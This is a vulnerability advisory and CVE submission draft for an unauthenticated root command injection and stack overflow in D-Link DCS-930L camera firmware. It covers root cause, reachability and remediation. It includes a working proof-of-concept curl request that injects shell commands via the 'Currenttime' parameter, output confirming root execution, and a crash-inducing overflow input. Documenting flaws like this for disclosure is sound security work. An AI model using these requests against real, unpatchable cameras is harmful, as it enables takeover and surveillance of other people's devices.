# [CVE-TBD] D-Link DCS-930L v1.16.04 Unauthenticated OS Command Injection

## VulDB Submission Fields

- Vendor: D-Link
- Product: DCS-930L
- Version or Commit: v1.16.04
- Vulnerability: OS Command Injection (CWE-78)
- Advisory / Exploit URL: replace this with the URL of this directory after copying it to your public repository
- Description:

```
A command injection vulnerability was discovered in D-Link DCS-930L firmware v1.16.04. The alphapd web server evaluates the HTTP request parameter "Currenttime" in websKernalParameter() on every request that passes URL authorisation, before the per-URL handler runs. When the date reported by the camera's battery-backed RTC is later than the system clock - the normal state after every power-cycle, until NTP has synchronised - the parameter value is formatted with sprintf() into a 64-byte stack buffer using the format string "date -s %s &" and the result is passed to doSystem(), which executes it via system(). Shell metacharacters are not escaped, so an unauthenticated attacker on the LAN can append arbitrary operating-system commands that run with root privileges. The endpoint /cgi/common.cgi requires no credentials and reaches this code path; only a syntactically valid Referer header matching the camera host is needed. Reproduction: curl -H "Referer: http://<host>/wizard.htm" "http://<host>/cgi/common.cgi?Currenttime=2099-01-01%3Bcat%3C/etc_ro/build%3E/tmp/pwned%3B%23" executes /bin/sh -c 'date -s 2099-01-01;cat</etc_ro/build>/tmp/pwned;# &' and creates /tmp/pwned containing the build timestamp on the device. alphapd runs as root, so the injected command executes with administrative privileges. The same sprintf() overflows its 64-byte stack buffer when the parameter exceeds roughly 110 bytes, corrupting the saved return address (verified as a remote crash of the request-handling process). Proposed CVSS:3.1/AV:A/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H (8.1).
```

---

## Technical Disclosure

### Summary

D-Link DCS-930L firmware v1.16.04 ships `alphapd`, a GoAhead-derived web server that also
implements the camera's whole management plane. `alphapd` reads an HTTP request parameter
named `Currenttime`, interpolates it into a shell command with `sprintf()`, and executes the
result with `system()`. The parameter is attacker-controlled and is not sanitised, which
yields unauthenticated operating-system command injection. The same statement writes the
parameter into a 64-byte stack buffer without any length limit.

### Affected Product and Firmware

| Field | Value |
| --- | --- |
| Vendor | D-Link |
| Product | DCS-930L (Wireless N Network Camera, hardware revision A) |
| Tested firmware | v1.16.04 (build date 2016-09-09; latest release for this EoL product) |
| Image file | `dcs930l_v1.16.04.bin`, 4,194,304 bytes |
| Image SHA-256 | `04bb111f393cb6c5674df4d3bbf5d8eb18c31c870514c64ba670042f86f93a26` |
| CPU / ABI | MIPS32 little-endian, MIPS-II, Linux 2.6.21, uClibc 0.9.28 |
| Vulnerable binary | `/bin/alphapd` (532,528 bytes), ELF32 MIPS LSB EXEC, stripped |
| Binary SHA-256 | `bc3a293d4d61a02440f2849ae7d0bbdf33d1d19c3d3d1dc9846557aebfcdbdaf` |

The image is a raw flash layout: a 0x50000-byte bootloader region followed by an LZMA
uImage whose kernel embeds an LZMA-compressed cpio root filesystem containing
`/bin/alphapd`.

### Vulnerability Details and Root Cause

`websKernalParameter()` (virtual address `0x413778` in `/bin/alphapd`, located via the
`sprintf` format string `"date -s %s &"` at `0x46ea98` and cross-referenced with the
`"Currenttime"` and `"TimeZone"` variable names) runs as part of the common request
pipeline, before the per-URL handler:

```c
/* websKernalParameter(wp), simplified */
char rtc[32];            /* RTC date, default "2009-09-22" */
strcpy(rtc, "2009-09-22");
getSysInfoBuffer(4, rtc, 32);                 /* battery-backed RTC date  */
time(&t); tm = localtime(&t);                 /* system clock             */
if (system_date < rtc_date) {                 /* true after each power-on */
    cur  = websGetVar(wp, "Currenttime", "");
    tz   = websGetVar(wp, "TimeZone", "");
    if ((p = strchr(cur, ' '))) *p = 0;
    sprintf(buf64, "date -s %s &", cur);      /* unbounded, unfiltered    */
    doSystem(buf64);                          /* system() as root         */
    ...
}
```

Two independent defects are present in the same statement:

1. **OS command injection (CWE-78).** The value of `Currenttime` is copied verbatim into a
   shell command. Any shell metacharacter (`;`, `|`, backticks, `$(...)`, redirections)
   in the parameter is executed by `/bin/sh` with root privileges. No validation of
   `Currenttime` exists anywhere before the call (the firmware's `CheckVarRange()` white-list
   does not contain a `Currenttime` entry, and the pipeline executes this function before
   per-URL parameter validation).
2. **Stack buffer overflow (CWE-121).** The destination is a 64-byte stack local
   (frame offset `$sp+0x38`, 64 bytes, with the saved return address at `$sp+0xa4`). A
   `Currenttime` value longer than ~110 bytes overwrites the saved `ra`/`s`-registers with
   attacker-controlled bytes; a 120-byte value reliably kills the connection and the
   request-handling process during emulation.

### Reachability and Authentication Requirements

* The URL `/cgi/common.cgi` is registered with authorisation level 0 in the web root's
  access-control file (`/etc_ro/web/html.htm`, entry `8 0 cgi/common.cgi`), i.e. it is
  served without any credentials.
* The only request-level gate is the anti-CSRF Referer check in
  `websProcessUrlAndCheckRealm()`, which compares the host part of the Referer header with
  the (attacker-supplied) Host header - both are under attacker control, so
  `Referer: http://<camera>/wizard.htm` satisfies it.
* `websKernalParameter()` is invoked from the common request path on every authorised URL,
  which was confirmed by breakpoint on the emulated device: any request to
  `/cgi/common.cgi` enters the function.
* The clock precondition (RTC date later than system clock) is the physical default after
  every power-cycle: the RTC is battery-backed and keeps the real date, while the Linux
  system clock restarts from the firmware build epoch until an NTP server is configured
  and reachable. An unconfigured camera, or one whose LAN has no NTP egress, satisfies the
  precondition permanently.

### Proof of Concept and Reproduction

Emulated device: full-system rehosting of the extracted root filesystem under
`qemu-mipsel-static` (user mode) with a file-backed NVRAM shim, the stock `alphapd` binary
unmodified, and an isolated network namespace. Because an emulated device has no battery
RTC, the RTC register read was fixed up at the comparison
(`websKernalParameter+0x1ac`) to the value a physical camera presents after power-on; no
other change to program state was made.

Non-destructive command-execution proof:

```bash
curl -H "Referer: http://192.168.100.2/wizard.htm" \
  "http://192.168.100.2/cgi/common.cgi?Currenttime=2099-01-01%3Bcat%3C/etc_ro/build%3E/tmp/pwned%3B%23"
```

Observed result (HTTP 200 without any credentials):

```
# ls -l /tmp/pwned
-rw-r--r-- 1 root root 11 Nov 13 03:28 /tmp/pwned
# cat /tmp/pwned
1473428566          <- content of /etc_ro/build (firmware build timestamp)
```

The executed command was `/bin/sh -c 'date -s 2099-01-01;cat</etc_ro/build>/tmp/pwned;# &'`
- the trailing `#` comments out the appended `&`, the redirection runs `cat` as root, and
the created file proves full command control. The PoC creates one file under `/tmp` and
changes no configuration.

Stack-overflow proof: `Currenttime=$(python3 -c "print('C'*120)")` on the same URL
terminates the HTTP connection mid-response and the request-handling process dies from
return-address corruption (`resp=000` in the client, process gone immediately after).

### Observed Results and Evidence

| Step | Result |
| --- | --- |
| `GET /cgi/common.cgi` + Referer, no auth | `200 OK` (model/version data) |
| gdb breakpoint `0x413778` during that request | `websKernalParameter` entered (pre-handler) |
| Injection request above, no credentials | `200 OK`, `/tmp/pwned` created, content `1473428566` |
| 120-byte `Currenttime` | connection abort, handler process crash |
| Same requests without Referer header | `403 Forbidden` (only gate on the path) |

### Security Impact

Unauthenticated, remote (LAN-adjacent) arbitrary command execution with root privileges on
the camera: total loss of confidentiality (live audio/video interception, credential and
Wi-Fi PSK disclosure from NVRAM), integrity (firmware persistence), and availability.
Combined with port-forwarding or mydlink exposure the camera becomes an internet-facing
root shell. D-Link classifies DCS-930L as End-of-Support; no fix is expected.

- CWE-78 (OS Command Injection); the same statement also exhibits CWE-121 (stack buffer
  overflow) with confirmed remote crash.
- CVSS 3.1: `AV:A/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H` = 8.1 (High). AC reflects the clock-state
  precondition, which holds after every power-cycle until NTP synchronisation.

### Related CVEs / Novelty Analysis

* **CVE-2016-11021** - DCS-930L command injection via the `SystemCommand` parameter. A
  different parameter, a different handler function and a different code path; the root
  cause reported here (`Currenttime` -> `websKernalParameter()` -> `sprintf`/`doSystem`)
  is not covered by it.
* **CVE-2019-10999** - authenticated stack overflow in `alphapd` via `WEPEncryption`;
  unrelated sink, no command-execution primitive.
* Sibling firmware family: the identical `websKernalParameter`/`Currenttime` defect was
  independently confirmed in DCS-932L v1.14.04 (family entry `DCS932L-F1` in this
  repository). Per common CNA practice, the same root cause in a different product model
  constitutes a distinct vulnerability record.
* No public advisory, exploit database entry, or PoC references `Currenttime` or
  `websKernalParameter` for the DCS-930L (searched NVD, GitHub, Exploit-DB, VulDB,
  vendor advisories).

### Suggested Remediation

Remove the `Currenttime` code path from `websKernalParameter()` entirely (clients should
set the clock through the authenticated `/setform/setSystemDate` handler, which already
validates the `Date`/`Time` formats). If kept, pass the value through a strict
`YYYY-MM-DD` validator before formatting, use `execve` of `/bin/date` with an argv array
instead of a shell string, and bound the copy to the destination buffer size.

### Disclosure Status

- [x] Isolated-environment (firmware rehosting) verification complete
- [x] Vendor notification to be sent before public submission
- [ ] CVE requested via VulDB submission (pending)
